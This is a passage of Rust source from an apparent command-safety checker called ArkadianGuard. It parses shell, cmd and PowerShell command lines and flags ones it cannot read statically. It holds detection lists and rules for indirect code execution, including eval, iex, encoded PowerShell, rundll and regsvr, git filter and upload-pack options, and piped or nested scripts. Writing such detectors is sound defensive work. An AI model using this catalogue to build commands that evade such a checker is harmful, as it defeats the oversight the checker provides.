        }
        false
    }

    fn powershell_option_unread(&mut self, lead: &str) -> bool {
        if !self.powershell_options || std::mem::take(&mut self.powershell_value_next) {
            return false;
        }
        match powershell_word(lead) {
            PowerShellWord::Unknown => return true,
            PowerShellWord::Value { glued } => self.powershell_value_next = !glued,
            PowerShellWord::Flag => {}
            PowerShellWord::Script | PowerShellWord::NotAnOption => {
                self.powershell_options = false;
            }
        }
        false
    }
}

const UNREADABLE_NESTED_SCRIPTS: &str =
    "nests scripts in more ways than ArkadianGuard reads one by one";

const SCRIPT_WORK_PER_BYTE: usize = 32;

const LEAST_SCRIPT_WORK: usize = 16 * 1024;

#[derive(Default)]
struct ScriptReads {
    read: std::collections::HashMap<(String, [bool; 4]), usize>,
    granted: usize,
    spent: usize,
    separated: bool,
    unticked: bool,
}

impl ScriptReads {
    fn grant(&mut self, bytes: usize) {
        self.granted = self
            .granted
            .max(LEAST_SCRIPT_WORK)
            .saturating_add(bytes.saturating_mul(SCRIPT_WORK_PER_BYTE));
    }

    fn already_read(&mut self, script: &str, depth: usize, cdpath: bool, may_run: bool) -> bool {
        let key = (
            script.to_owned(),
            [cdpath, may_run, self.separated, self.unticked],
        );
        if self.read.get(&key).is_some_and(|known| *known <= depth) {
            return true;
        }
        self.read.insert(key, depth);
        false
    }

    fn spend(&mut self, script: &str) -> bool {
        self.spent = self.spent.saturating_add(script.len().max(1));
        self.spent <= self.granted
    }
}

#[cfg(test)]
fn unreadable_part(text: &str, depth: usize, cdpath: bool) -> Option<&'static str> {
    let mut reads = ScriptReads::default();
    reads.grant(text.len());
    unreadable_script(text, depth, cdpath, true, &mut reads)
}

fn unreadable_nested_script(
    script: &str,
    depth: usize,
    cdpath: bool,
    may_run: bool,
    reads: &mut ScriptReads,
) -> Option<&'static str> {
    if depth > MAX_NESTED_SETTINGS || reads.already_read(script, depth, cdpath, may_run) {
        return None;
    }
    if !reads.spend(script) {
        return Some(UNREADABLE_NESTED_SCRIPTS);
    }
    unreadable_script(script, depth, cdpath, may_run, reads)
}

fn unreadable_script(
    text: &str,
    depth: usize,
    cdpath: bool,
    may_run: bool,
    reads: &mut ScriptReads,
) -> Option<&'static str> {
    if depth == 0
        && let Some(why) = changes_where_paths_lead(text)
    {
        return Some(why);
    }
    let lower_text = text.to_ascii_lowercase();
    let worth_reading = holds_any(
        text,
        &['$', '`', '(', '%', '*', '?', '[', '{', '<', '|', '!', '~'],
    ) || (!text.is_ascii() && text.contains(OPTION_DASHES))
        || names_a_reading_sign(&lower_text)
        || names_r(text)
        || (holds_any(text, &['"', '\'', '\\', '^'])
            && names_a_reading_sign(&without_quoting(text)));
    if depth > MAX_NESTED_SETTINGS || !worth_reading {
        return None;
    }
    if lower_text.contains("cdpath") {
        return Some(UNREADABLE_CDPATH);
    }
    if BUILT_CODE_SIGNS
        .iter()
        .any(|sign| lower_text.contains(sign))
    {
        return Some(UNREADABLE_BUILT_CODE);
    }
    if names_powershell(&lower_text) && calls_a_computed_command(text) {
        return Some(UNREADABLE_BUILT_CODE);
    }
    if lower_text.contains("<(") || lower_text.contains(">(") {
        return Some(UNREADABLE_PATH);
    }
    if text.contains('~')
        && text
            .split(|c: char| c.is_whitespace() || SHELL_WORD_ENDS.contains(&c))
            .any(unread_tilde)
    {
        return Some(UNREADABLE_TILDE);
    }
    let known = working_folder_as_top(text);
    let lower = known.to_ascii_lowercase();
    if lower
        .match_indices("${pwd")
        .any(|(at, start)| !lower[at + start.len()..].starts_with(identifier_char))
    {
        return Some(UNREADABLE_PWD);
    }
    if !reads.unticked
        && lower.contains("add")
        && adds_a_type_from_unread_code(&known, reads.separated)
    {
        return Some(UNREADABLE_BUILT_CODE);
    }
    let words = command_words(&known);
    unreadable_words(&words, text, depth, (cdpath, may_run), reads).or_else(
        || match with_env_splits(&words) {
            EnvSplits::Absent => None,
            EnvSplits::Words(split) => {
                unreadable_words(&split, text, depth, (cdpath, may_run), reads)
            }
            EnvSplits::Unreadable => Some(UNREADABLE_ENV_SPLIT),
        },
    )
}

fn unreadable_words(
    words: &[CommandWord],
    text: &str,
    depth: usize,
    (cdpath, may_run): (bool, bool),
    reads: &mut ScriptReads,
) -> Option<&'static str> {
    if let Some(why) = runs_a_command_from_an_option(words) {
        return Some(why);
    }
    let ScriptWords { pattern, plain } = if holds_any(text, &['*', '?', '[', '{', '(']) {
        script_words(
            words,
            PatternScan {
                depth: 0,
                names_a_program: true,
            },
        )
    } else {
        ScriptWords::default()
    };
    if pattern && may_run && (depth == 0 || words.len() > 1) {
        return Some(UNREADABLE_PATTERN);
    }
    let reads_a_file = words.iter().any(|w| w.separator && w.text == "<");
    let launcher_here = reads_a_file
        && words.iter().any(|w| {
            !w.separator
                && (LAUNCHERS.contains(&base_program(&w.text).as_str())
                    || w.windows_base()
                        .is_some_and(|name| LAUNCHERS.contains(&name.as_str())))
        });
    let mut state = ReadingState {
        command_start: true,
        cdpath,
        ..ReadingState::default()
    };
    let mut scripts: Vec<&str> = Vec::new();
    let mut plain_scripts: Vec<&str> = Vec::new();
    for (at, word) in words.iter().enumerate() {
        if word.separator {
            if (state.folder_next || state.folder_run) && word.text.starts_with(['(', '{']) {
                return Some(UNREADABLE_FOLDER);
            }
            let folder_after_redirect = redirect_part(words, at).then_some((
                state.folder_next,
                state.folder_run,
                state.cdpath_folder_next,
            ));
            if word.text == "<" && launcher_here {
                return Some(UNREADABLE_INPUT);
            }
            if state.end_input_code(&word.text) {
                return Some(UNREADABLE_INPUT_CODE);
            }
            if word.text == "|" {
                state.piped = true;
                state.receiving = true;
                state.feeder = std::mem::take(&mut state.program);
            } else if word.text.starts_with([';', '&', '\n', '\r']) || word.text == "||" {
                state.receiving = false;
            }
            if word.text.starts_with("<<") {
                state.here_text = true;
            }
            state.command_start = !word.text.starts_with(['<', '>']);
            if state.command_start {
                state.end_command();
            }
            (
                state.folder_next,
                state.folder_run,
                state.cdpath_folder_next,
            ) = folder_after_redirect.unwrap_or_default();
            state.script_run = false;
            continue;
        }
        let folder_word = (state.folder_next || state.folder_run)
            && !redirect_target(words, at)
            && !stream_before_redirect(words, at);
        let lead = state.without_environment(word.text.trim_start_matches(['!', '@']));
        let base = base_program(lead);
        let windows_name = word
            .windows_base()
            .filter(|name| names_a_known_program(name) && !names_a_known_program(&base));
        let program_base: &str = windows_name.as_deref().unwrap_or(&base);
        let program_base = versioned_program(program_base).unwrap_or(program_base);
        let script_word = state.script_run && word.raw != text;
        let only_names_cmd = program_base == "cmd" && !word.raw.contains(char::is_whitespace);
        if script_word && !only_names_cmd && plain.contains(&at) {
            plain_scripts.push(&word.raw);
        } else if script_word && !only_names_cmd {
            scripts.push(&word.raw);
        }
        if folder_word && state.folder_next && names_the_folder_stack(lead) {
            return Some(UNREADABLE_FOLDER);
        }
        if folder_word && has_unknown_variable(&word.text) {
            return Some(UNREADABLE_FOLDER);
        }
        if folder_word
            && ((state.folder_run && word.raw.contains(PATTERN_SIGNS))
                || (state.folder_next && continues_in_a_group(words, at)))
        {
            return Some(UNREADABLE_FOLDER);
        }
        if folder_word {
            let option =
                (lead.len() > 1 && lead.starts_with('-')) || lead.eq_ignore_ascii_case("/d");
            if let Some(value) = option_glued_value(lead) {
                if folder_unreadable(value) {
                    return Some(UNREADABLE_FOLDER);
                }
            } else if !option {
                let folder = start_folder_switch(lead).unwrap_or(lead);
                if folder_unreadable(folder) {
                    return Some(UNREADABLE_FOLDER);
                }
                if std::mem::take(&mut state.cdpath_folder_next)
                    && state.cdpath
                    && cdpath_may_lead_elsewhere(folder)
                {
                    return Some(UNREADABLE_CDPATH_FOLDER);
                }
                state.folder_next = false;
            }
        }
        if state.command_start
            && (lead.starts_with(['$', '%', '`']) || has_closed_substitution(lead))
            && !is_assignment(lead)
            && !sets_a_variable(lead, words.get(at + 1))
        {
            return Some(UNREADABLE_PROGRAM);
        }
        let wrapped_word = state.wrapped;
        if wrapped_word {
            if has_closed_substitution(&word.text)
                || (!is_assignment(lead)
                    && (has_unknown_variable(&word.text)
                        || (word.raw.contains("${") && !word.text.contains("${"))))
            {
                return Some(UNREADABLE_PROGRAM);
            }
            if state.run_wrapper_reads_input(lead) {
                return Some(UNREADABLE_INPUT_CODE);
            }
            state.wrapped = state.wrapper_waits_after(lead);
        }
        state.read_run_wrapper(lead, program_base, state.command_start || wrapped_word);
        if state.command_start || wrapped_word {
            if unread_program_name(lead, &base) || unread_program_name(&word.raw, program_base) {
                return Some(UNREADABLE_PROGRAM_NAME);
            }
            if PROGRAM_WRAPPERS.contains(&program_base) {
                state.start_wrapper(program_base);
            }
        }
        if !script_word && path_with_substitution(&word.text) {
            return Some(UNREADABLE_PATH);
        }
        if base == "iex" || state.runs_inline_code(lead) {
            return Some(if base == "iex" {
                UNREADABLE_BUILT_CODE
            } else {
                UNREADABLE_INLINE_CODE
            });
        }
        if INLINE_CODE_PROGRAMS.contains(&program_base) {
            state.interpreter.clear();
            state.interpreter.push_str(program_base);
            state.interpreter_value_next = false;
            state.interpreter_stop_next = false;
        }
        if state.read_input_code(lead, program_base, wrapped_word, words.get(at + 1)) {
            return Some(UNREADABLE_INPUT_CODE);
        }
        if wrapped_word && lead.contains(char::is_whitespace) {
            scripts.push(&word.raw);
        }
        let launcher_argument = !state.command_start
            && (LAUNCHERS.contains(&state.program.as_str())
                || LAUNCHERS.contains(&state.previous.as_str())
                || matches!(state.previous.as_str(), "." | "source"));
        if word.dollar_quoted
            && (word.dollar_escapes
                || depth > 0
                || (state.command_start && !is_assignment(lead))
                || wrapped_word
                || state.folder_run
                || script_word
                || launcher_argument
                || state.input_code.takes_code_from_input()
                || word.text.contains('/'))
        {
            return Some(UNREADABLE_DOLLAR_QUOTE);
        }
        if path_beside_substitution(&word.text)
            || (has_substitution(lead) && launcher_argument && !script_word)
        {
            return Some(UNREADABLE_PATH);
        }
        let program_word = state.command_start
            && !is_assignment(lead)
            && !sets_a_variable(lead, words.get(at + 1));
        if variable_beside_separator(&word.text)
            || ((program_word || (launcher_argument && !script_word))
                && has_unknown_variable(&word.text))
        {
            return Some(UNREADABLE_VARIABLE);
        }
        if state.command_start {
            state.program.clear();
            state.program.push_str(program_base);
        }
        if FOLDER_CHANGERS.contains(&base.as_str()) {
            state.folder_next = true;
            state.folder_run = true;
            state.cdpath_folder_next = CDPATH_FOLDER_CHANGERS.contains(&base.as_str());
        }
        if let Some(rest) = glued_folder_change(lead) {
            if folder_unreadable(rest) {
                return Some(UNREADABLE_FOLDER);
            }
            state.folder_run = true;
        }
        match folder_option(lead, &state.program, true) {
            Some(Some(folder)) if folder_unreadable(&folder) || continues_in_a_group(words, at) => {
                return Some(UNREADABLE_FOLDER);
            }
            Some(None) => state.folder_next = true,
            _ => {}
        }
        state.powershell |= POWERSHELL_NAMES.contains(&program_base);
        state.shell |= SHELLS_WITH_SCRIPT_OPTION.contains(&program_base);
        state.cmd |= program_base == "cmd";
        if state.reads_as_cmd_option(lead, program_base) {
            return Some(UNREADABLE_INPUT);
        }
        if state.powershell && encoded_powershell_option(lead) {
            return Some(UNREADABLE_ENCODED);
        }
        if POWERSHELL_NAMES.contains(&program_base) {
            state.powershell_options = true;
            state.powershell_value_next = false;
        } else if state.powershell_option_unread(lead) {
            return Some(UNREADABLE_POWERSHELL_OPTION);
        }
        if is_shell_name(program_base) {
            state.shell_word = true;
            state.stream_shell |= state.piped;
            let runs_as_program = state.command_start
                || wrapped_word
                || COMMAND_PREFIXES.contains(&state.previous.as_str())
                || WRAPPERS.contains(&state.previous.as_str());
            if state.receiving
                && runs_as_program
                && !feeds_readable_text(&state.feeder, state.here_text)
            {
                return Some(UNREADABLE_INPUT);
            }
        }
        if base == "eval"
            || SCRIPT_OPTIONS.contains(&lead.to_ascii_lowercase().as_str())
            || (state.shell && short_options_with_c(lead))
            || (state.powershell && powershell_script_option(lead).is_some())
            || (state.cmd && cmd_runs_script(lead))
        {
            state.script_run = true;
            state.script_first_next = true;
        }
        state.command_start = state.command_start
            && (lead == "!" || is_assignment(lead) || COMMAND_PREFIXES.contains(&base.as_str()));
        state.previous = if lead == "." { lead.to_owned() } else { base };
    }
    if state.cmd_open || state.input_code.takes_code_from_input() {
        return Some(UNREADABLE_INPUT_CODE);
    }
    if state.stream_shell || (state.here_text && state.shell_word) {
        if state.stream_shell && unescaped_backslash_signs(text) {
            return Some(UNREADABLE_ESCAPES);
        }
        if state.stream_shell && may_run && pattern_before_the_last_pipe(words) {
            return Some(UNREADABLE_PATTERN);
        }
        scripts.extend(
            words
                .iter()
                .filter(|w| !w.separator && w.raw.contains(char::is_whitespace))
                .map(|w| w.raw.as_str()),
        );
    }
    let mut read = std::collections::HashSet::new();
    scripts
        .into_iter()
        .map(|script| (script, may_run))
        .chain(plain_scripts.into_iter().map(|script| (script, false)))
        .filter(|script| read.insert(*script))
        .find_map(|(script, may_run)| {
            unreadable_nested_script(script, depth + 1, cdpath, may_run, reads)
        })
}

const WRAPPERS: &[&str] = &["exec", "nice", "nohup", "timeout", "busybox"];

const FOLDER_CHANGE_SIGNS: &[&str] = &["sl", "wo", "location", "exec-path", "--c"];

fn may_change_folder(text: &str) -> bool {
    if text.contains('d') || text.contains('D') || text.contains('C') {
        return true;
    }
    let lower = text.to_ascii_lowercase();
    FOLDER_CHANGE_SIGNS.iter().any(|sign| lower.contains(sign))
}

fn last_command_word(token: &str) -> &str {
    if !holds_any(token, &SHELL_SEPARATORS) {
        return token.trim_start_matches('!');
    }
    token
        .rsplit(SHELL_SEPARATORS)
        .next()
        .unwrap_or_default()
        .trim_start_matches('!')
}

fn command_base(token: &str) -> String {
    let last = last_command_word(token).trim_start_matches('@');
    let file = last.rsplit(['/', '\\']).next().unwrap_or_default();
    if file.len() > 64 || !file.starts_with(['c', 'C', 'e', 'E', 'p', 'P', 's', 'S']) {
        return String::new();
    }
    base_program(last)
}

const GLUED_FOLDER_CHANGERS: &[&str] = &["chdir", "pushd", "cd"];

fn glued_folder_change(token: &str) -> Option<&str> {
    if token
        .bytes()
        .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-'))
    {
        return None;
    }
    let word = last_command_word(token).trim_start_matches('@');
    if let Some(folder) = word
        .get(.."start".len())
        .filter(|head| head.eq_ignore_ascii_case("start"))
        .and_then(|_| start_folder_switch(&word["start".len()..]))
    {
        return Some(folder);
    }
    let rest = GLUED_FOLDER_CHANGERS.iter().find_map(|changer| {
        let rest = word
            .get(..changer.len())
            .filter(|head| head.eq_ignore_ascii_case(changer))
            .map(|_| &word[changer.len()..])?;
        rest.starts_with(|c: char| !c.is_alphanumeric() && c != '_' && c != '-')
            .then_some(rest)
    })?;
    Some(start_folder_switch(rest).unwrap_or(rest))
}

fn option_glued_value(token: &str) -> Option<&str> {
    token
        .starts_with('-')
        .then(|| token.split_once(':').map(|(_, value)| value))
        .flatten()
        .filter(|value| !value.is_empty())
}

fn changes_folder_with(token: &str, base: &str) -> bool {
    let switched = last_command_word(token)
        .split_once('/')
        .is_some_and(|(head, _)| {
            FOLDER_CHANGERS
                .iter()
                .any(|changer| changer.eq_ignore_ascii_case(head))
        });
    switched || FOLDER_CHANGERS.contains(&base)
}

fn start_folder_switch(token: &str) -> Option<&str> {
    let rest = token.strip_prefix('/')?;
    rest.get(..1)
        .is_some_and(|d| d.eq_ignore_ascii_case("d"))
        .then(|| &rest[1..])
}

fn redirect_part(words: &[CommandWord], at: usize) -> bool {
    let sign = |at: usize| words.get(at).filter(|word| word.separator);
    let Some(word) = sign(at) else {
        return false;
    };
    if word.text.starts_with(['<', '>']) {
        return true;
    }
    let after_redirect = || at > 0 && word.glued && redirects_a_stream(sign(at - 1));
    let before_redirect =
        || sign(at + 1).is_some_and(|next| next.glued && next.text.starts_with('>'));
    match word.text.as_str() {
        "&" => after_redirect() || before_redirect(),
        "|" => after_redirect(),
        _ => false,
    }
}

fn redirect_target(words: &[CommandWord], at: usize) -> bool {
    at > 0 && redirect_part(words, at - 1)
}

fn stream_before_redirect(words: &[CommandWord], at: usize) -> bool {
    !words[at].text.is_empty()
        && words[at].text.bytes().all(|b| b.is_ascii_digit())
        && words
            .get(at + 1)
            .is_some_and(|next| next.glued && redirects_a_stream(Some(next)))
}

fn continues_in_a_group(words: &[CommandWord], at: usize) -> bool {
    words
        .get(at + 1)
        .is_some_and(|next| next.separator && next.glued && next.text.starts_with(['{', '(']))
}

fn folders_after_redirects(text: &str) -> Vec<String> {
    let mut out = Vec::new();
    if !holds_any(text, &['<', '>']) {
        return out;
    }
    let slashed = text.contains('\\').then(|| text.replace('\\', "/"));
    for spelling in std::iter::once(text).chain(slashed.as_deref()) {
        let words = command_words(spelling);
        let mut program = String::new();
        let mut folder_next = false;
        let mut folder_run = false;
        let mut redirected = false;
        for (at, word) in words.iter().enumerate() {
            if word.separator {
                if redirect_part(&words, at) {
                    redirected = true;
                } else {
                    program.clear();
                    folder_next = false;
                    folder_run = false;
                    redirected = false;
                }
                continue;
            }
            if redirect_target(&words, at) || stream_before_redirect(&words, at) {
                continue;
            }
            let lead = word.raw.trim_start_matches(['!', '@']);
            let base = base_program(lead);
            let option = lead.len() > 1 && lead.starts_with('-');
            if folder_next || folder_run {
                let named = option_glued_value(lead)
                    .or_else(|| start_folder_switch(lead))
                    .or((!option).then_some(lead))
                    .filter(|folder| !folder.is_empty());
                if let Some(folder) = named {
                    if redirected {
                        out.push(folder.to_owned());
                    }
                    folder_next = false;
                }
            }
            if program.is_empty() {
                program.push_str(&base);
            }
            if changes_folder_with(lead, &base) || glued_folder_change(lead).is_some() {
                folder_next = true;
                folder_run = true;
            }
            folder_next |= program == "start" && lead.eq_ignore_ascii_case("/d");
            match folder_option(lead, &program, true) {
                Some(Some(folder)) if redirected => out.push(folder),
                Some(None) => folder_next = true,
                _ => {}
            }
        }
    }
    out
}

const UNREADABLE_PATTERN: &str =
    "runs a script whose path is a pattern (* ? [ {) that the shell fills in";

const PATTERN_SIGNS: &[char] = &['*', '?', '['];

const PROGRAMS_WITH_WORDS_ONLY: &[&str] = &[
    "echo",
    "printf",
    "write-output",
    "write-host",
    "grep",
    "egrep",
    "fgrep",
    "rg",
    "ls",
    "dir",
    "cat",
    "type",
    "which",
    "where",
    "test",
    "[",
    "[[",
    "head",
    "tail",
    "wc",
    "find",
    "tar",
    "file",
    "stat",
    "touch",
    "rm",
    "cp",
    "mv",
    "mkdir",
    "for",
    "select",
    "case",
    "function",
];

const PROGRAMS_READING_FILE_ARGUMENTS: &[&str] = &[
    "awk", "gawk", "mawk", "nawk", "sed", "find", "prettier", "eslint",
];

const PROGRAMS_WITH_A_SCRIPT_FILE_OPTION: &[&str] = &["awk", "gawk", "mawk", "nawk", "sed"];

const SCRIPT_OPENERS: &[&str] = &[
    "source",
    "start-process",
    "saps",
    "invoke-item",
    "ii",
    "import-module",
    "ipmo",
    "start-job",
    "sajb",
    "start-threadjob",
    "invoke-command",
    "icm",
    "expect",
    "rundll",
    "regsvr",
];

struct RunOptions {
    programs: &'static [&'static str],
    options: &'static [&'static str],
}

const PROGRAMS_WITH_RUN_OPTIONS: &[RunOptions] = &[
    RunOptions {
        programs: &["vim", "vi", "nvim", "gvim", "view", "ex"],
        options: &["-S", "-u", "-s"],
    },
    RunOptions {
        programs: &["emacs", "emacsclient"],
        options: &["--script", "--load", "-l"],
    },
    RunOptions {
        programs: &["gdb", "lldb"],
        options: &["--command", "--source", "-x", "-s"],
    },
    RunOptions {
        programs: &["cmake"],
        options: &["-P", "-C"],
    },
];

const COMMAND_OPTIONS: &[&str] = &[
    "foreach",
    "--exec",
    "--extcmd",
    "--tree-filter",
    "--index-filter",
    "--msg-filter",
    "--env-filter",
    "--parent-filter",
    "--commit-filter",
    "--tag-name-filter",
    "--upload-pack",
    "--receive-pack",
];

const SUBCOMMANDS_RUNNING_AFTER_X: &[&str] = &["rebase", "difftool"];

const COMMAND_VARIABLE_PARTS: &[&str] = &[
    "EDITOR",
    "PAGER",
    "VISUAL",
    "GIT_SSH",
    "ASKPASS",
    "EXTERNAL_DIFF",
    "BROWSER",
    "SHELL",
    "_COMMAND",
];

const PYTHON_MODULES_RUNNING_A_SCRIPT: &[&str] = &[
    "runpy", "pdb", "ipdb", "cprofile", "profile", "trace", "coverage", "debugpy",
];

const RUNNING_SUBCOMMANDS: &[&str] = &["run", "exec", "x", "dlx", "repl", "tool"];

const SHELL_FILE_OPTIONS: &[&str] = &["--rcfile", "--init-file"];

fn takes_a_script(base: &str) -> bool {
    (LAUNCHERS.contains(&base) && !PROGRAMS_READING_FILE_ARGUMENTS.contains(&base))
        || INPUT_CODE_PROGRAMS.contains(&base)
        || PROGRAM_WRAPPERS.contains(&base)
        || SCRIPT_OPENERS.contains(&base)
        || is_shell_name(base)
}

fn without_variables(word: &str) -> String {
    let plain = outside_substitutions(word);
    let mut out = String::with_capacity(plain.len());
    let mut from = 0;
    for used in variable_uses(&plain) {
        out.push_str(&plain[from..used.start]);
        from = used.end;
    }
    out.push_str(&plain[from..]);
    out
}

fn names_a_powershell_type(word: &str) -> bool {
    word.starts_with('[')
        && (word.contains("]::") || word.contains("]$"))
        && !word.contains(['/', '\\'])
}

fn is_a_pattern(word: &CommandWord) -> bool {
    let has_pattern = |text: &str| {
        text.contains(PATTERN_SIGNS)
            && !text.starts_with("http://")
            && !text.starts_with("https://")
            && !names_a_powershell_type(text)
            && without_variables(text).contains(PATTERN_SIGNS)
    };
    has_pattern(&word.text)
        || (!word
            .raw
            .contains(|c: char| c.is_whitespace() || is_command_separator(c))
            && has_pattern(&word.raw))
}

fn pattern_before_the_last_pipe(words: &[CommandWord]) -> bool {
    words
        .iter()
        .rposition(|word| word.separator && word.text == "|")
        .is_some_and(|pipe| words[..pipe].iter().any(is_a_pattern))
}

fn brace_choices(words: &[CommandWord]) -> std::collections::HashMap<usize, usize> {
    let mut found = std::collections::HashMap::new();
    let mut open: Vec<(usize, bool)> = Vec::new();
    let in_a_path = |at: usize| {
        words
            .get(at)
            .is_some_and(|word| !word.separator && word.raw.contains(['/', '\\']))
    };
    for (at, word) in words.iter().enumerate() {
        if !word.glued {
            open.clear();
        }
        if !word.separator {
            if let Some((_, choice)) = open.last_mut() {
                *choice |= word.raw.contains(',') || word.raw.contains("..");
            }
        } else if word.text.starts_with('{') {
            open.extend(word.text.bytes().map(|_| (at, false)));
        } else if word.text.starts_with('}') {
            for _ in 0..word.text.len() {
                let Some((start, choice)) = open.pop() else {
                    break;
                };
                let path_around = (words[start].glued && start > 0 && in_a_path(start - 1))
                    || (words.get(at + 1).is_some_and(|next| next.glued) && in_a_path(at + 1));
                if choice || path_around {
                    found.insert(start, at);
                }
            }
        } else {
            open.clear();
        }
    }
    found
}

enum ScriptWatch {
    Program,
    Script {
        runner: String,
        value_next: bool,
        skipped: usize,
    },
    FileOption {
        value_next: bool,
    },
    RunOption {
        options: &'static [&'static str],
        value_next: bool,
    },
    Aliases,
    Code,
    Words {
        may_run_more: bool,
    },
}

impl ScriptWatch {
    fn after_program(base: &str) -> Self {
        if takes_a_script(base) {
            ScriptWatch::Script {
                runner: base.to_owned(),
                value_next: false,
                skipped: usize::from(matches!(base, "flock" | "start")),
            }
        } else if PROGRAMS_WITH_A_SCRIPT_FILE_OPTION.contains(&base) {
            ScriptWatch::FileOption { value_next: false }
        } else if let Some(known) = PROGRAMS_WITH_RUN_OPTIONS
            .iter()
            .find(|known| known.programs.contains(&base))
        {
            ScriptWatch::RunOption {
                options: known.options,
                value_next: false,
            }
        } else if base == "trap" {
            ScriptWatch::Code
        } else if base == "alias" {
            ScriptWatch::Aliases
        } else {
            ScriptWatch::Words {
                may_run_more: !PROGRAMS_WITH_WORDS_ONLY.contains(&base),
            }
        }
    }
}

fn option_before_a_script(runner: &str, lead: &str) -> Option<ScriptWatch> {
    let shell = SHELLS_WITH_SCRIPT_OPTION.contains(&runner);
    let powershell = POWERSHELL_NAMES.contains(&runner);
    let slash_options = matches!(
        runner,
        "cmd" | "start" | "call" | "runas" | "wscript" | "cscript" | "msbuild" | "nmake" | "regsvr"
    ) || powershell;
    if (shell && lead == "-") || lead.starts_with(":::") {
        return Some(ScriptWatch::Script {
            runner: runner.to_owned(),
            value_next: false,
            skipped: 0,
        });
    }
    let option = lead.len() > 1
        && (lead.starts_with('-')
            || (shell && lead.starts_with('+'))
            || (slash_options
                && lead.starts_with('/')
                && !lead.trim_start_matches('/').contains(['/', '\\'])));
    if !option {
        return None;
    }
    let lower = lead.to_ascii_lowercase();
    let command_next = (shell && (short_options_with_c(lead) || lower == "--command"))
        || (runner == "cmd" && cmd_runs_script(lead))
        || (powershell && powershell_script_option(lead).is_some());
    if command_next {
        return Some(ScriptWatch::Program);
    }
    let value_next = if shell {
        shell_option_values(lead) > 0 || SHELL_FILE_OPTIONS.contains(&lower.as_str())
    } else if powershell {
        matches!(
            powershell_word(lead),
            PowerShellWord::Value { glued: false } | PowerShellWord::Unknown
        )
    } else if INPUT_CODE_PROGRAMS.contains(&runner) {
        match input_option(runner, lead) {
            InputOption::CodeHere => {
                return Some(ScriptWatch::Words {
                    may_run_more: false,
                });
            }
            option => matches!(option, InputOption::Value),
        }
    } else {
        runner != "cmd" && lead != "--" && !lead.contains(['=', ':'])
    };
    Some(ScriptWatch::Script {
        runner: runner.to_owned(),
        value_next,
        skipped: 0,
    })
}

fn word_before_a_script(watch: ScriptWatch, lead: &str, base: &str) -> ScriptWatch {
    match watch {
        ScriptWatch::Program
            if base == "coproc" || (COMMAND_PREFIXES.contains(&base) && !takes_a_script(base)) =>
        {
            ScriptWatch::Program
        }
        ScriptWatch::Program if lead == "." => ScriptWatch::after_program("source"),
        ScriptWatch::Program => ScriptWatch::after_program(base),
        ScriptWatch::Words { may_run_more: true } if takes_a_script(base) => {
            ScriptWatch::after_program(base)
        }
        ScriptWatch::Words { may_run_more: true } if SCRIPT_OPTIONS.contains(&lead) => {
            ScriptWatch::Program
        }
        ScriptWatch::Words { may_run_more: true } if COMMAND_OPTIONS.contains(&lead) => {
            ScriptWatch::Code
        }
        ScriptWatch::Code => word_before_a_script(ScriptWatch::Program, lead, base),
        ScriptWatch::FileOption { .. } => ScriptWatch::FileOption {
            value_next: lead == "--file" || (lead.ends_with('f') && short_flags_with(lead, &['f'])),
        },
        ScriptWatch::RunOption { options, .. } => ScriptWatch::RunOption {
            options,
            value_next: options.contains(&lead),
        },
        ScriptWatch::Script {
            runner,
            value_next,
            skipped,
        } => {
            if let Some(next) = option_before_a_script(&runner, lead) {
                return next;
            }
            if takes_a_script(base) {
                return ScriptWatch::after_program(base);
            }
            let wrapper = PROGRAM_WRAPPERS.contains(&runner.as_str());
            let lower = lead.to_ascii_lowercase();
            let still_before = value_next
                || (wrapper
                    && (lead.starts_with(|c: char| c.is_ascii_digit())
                        || is_assignment(lead)
                        || stands_before_a_program(&runner, lead)))
                || (!wrapper && RUNNING_SUBCOMMANDS.contains(&lower.as_str()))
                || (runner.starts_with("py")
                    && PYTHON_MODULES_RUNNING_A_SCRIPT.contains(&lower.as_str()));
            if still_before || skipped > 0 {
                return ScriptWatch::Script {
                    runner,
                    value_next: false,
                    skipped: if still_before { skipped } else { skipped - 1 },
                };
            }
            if wrapper {
                return ScriptWatch::after_program(base);
            }
            ScriptWatch::Words {
                may_run_more: false,
            }
        }
        words => words,
    }
}

fn pattern_in_a_script_path(
    words: &[CommandWord],
    at: usize,
    lead: &str,
    choices: &std::collections::HashMap<usize, usize>,
    program: bool,
) -> bool {
    if matches!(lead, "[" | "[[" | "?" | "-?" | "/?") {
        return false;
    }
    let group_follows = continues_in_a_group(words, at);
    is_a_pattern(&words[at])
        || (group_follows
            && (choices.contains_key(&(at + 1))
                || (words[at + 1].text.starts_with('(')
                    && (!program || (lead.len() > 1 && lead.ends_with(['@', '+', '!']))))))
}

#[derive(Default)]
struct ScriptWords {
    pattern: bool,
    plain: std::collections::HashSet<usize>,
}

#[derive(Clone, Copy)]
struct PatternScan {
    depth: usize,
    names_a_program: bool,
}

impl PatternScan {
    fn finds_in(self, code: &str, names_a_program: bool) -> bool {
        self.depth < MAX_NESTED_SETTINGS
            && code.contains(['*', '?', '[', '{', '('])
            && script_words(
                &command_words(code),
                PatternScan {
                    depth: self.depth + 1,
                    names_a_program,
                },
            )
            .pattern
    }

    fn finds_inside(
        self,
        word: &CommandWord,
        watch: &ScriptWatch,
        subcommand_runs_x: bool,
    ) -> bool {
        if matches!(watch, ScriptWatch::FileOption { .. })
            || !word.raw.contains(['*', '?', '[', '{', '('])
        {
            return false;
        }
        if substitution_bodies(&word.text)
            .into_iter()
            .any(|code| self.finds_in(code, true))
        {
            return true;
        }
        let assigned = word.raw.split_once('=').filter(|(name, _)| {
            matches!(watch, ScriptWatch::Aliases)
                || COMMAND_OPTIONS.contains(name)
                || names_a_command_variable(name)
        });
        if let Some((_, code)) = assigned {
            return self.finds_in(code, true);
        }
        let quoted_command = word.raw.contains(char::is_whitespace);
        match watch {
            ScriptWatch::Code => self.finds_in(&word.raw, true),
            ScriptWatch::Words { may_run_more: true } if subcommand_runs_x => {
                self.finds_in(&word.raw, true)
            }
            ScriptWatch::Program | ScriptWatch::Words { may_run_more: true } if quoted_command => {
                self.finds_in(&word.raw, false)
            }
            _ => false,
        }
    }
}

fn names_a_command_variable(name: &str) -> bool {
    let upper = name.to_ascii_uppercase();
    !name.contains(|c: char| c.is_whitespace() || matches!(c, '/' | '\\'))
        && COMMAND_VARIABLE_PARTS
            .iter()
            .any(|part| upper.contains(part))
}

fn substitution_bodies(text: &str) -> Vec<&str> {
    let mut bodies = Vec::new();
    let mut at = 0;
    while let Some(found) = text[at..].find(['$', '`']) {
        let start = at + found;
        if text[start..].starts_with('`') {
            let end = text[start + 1..]
                .find('`')
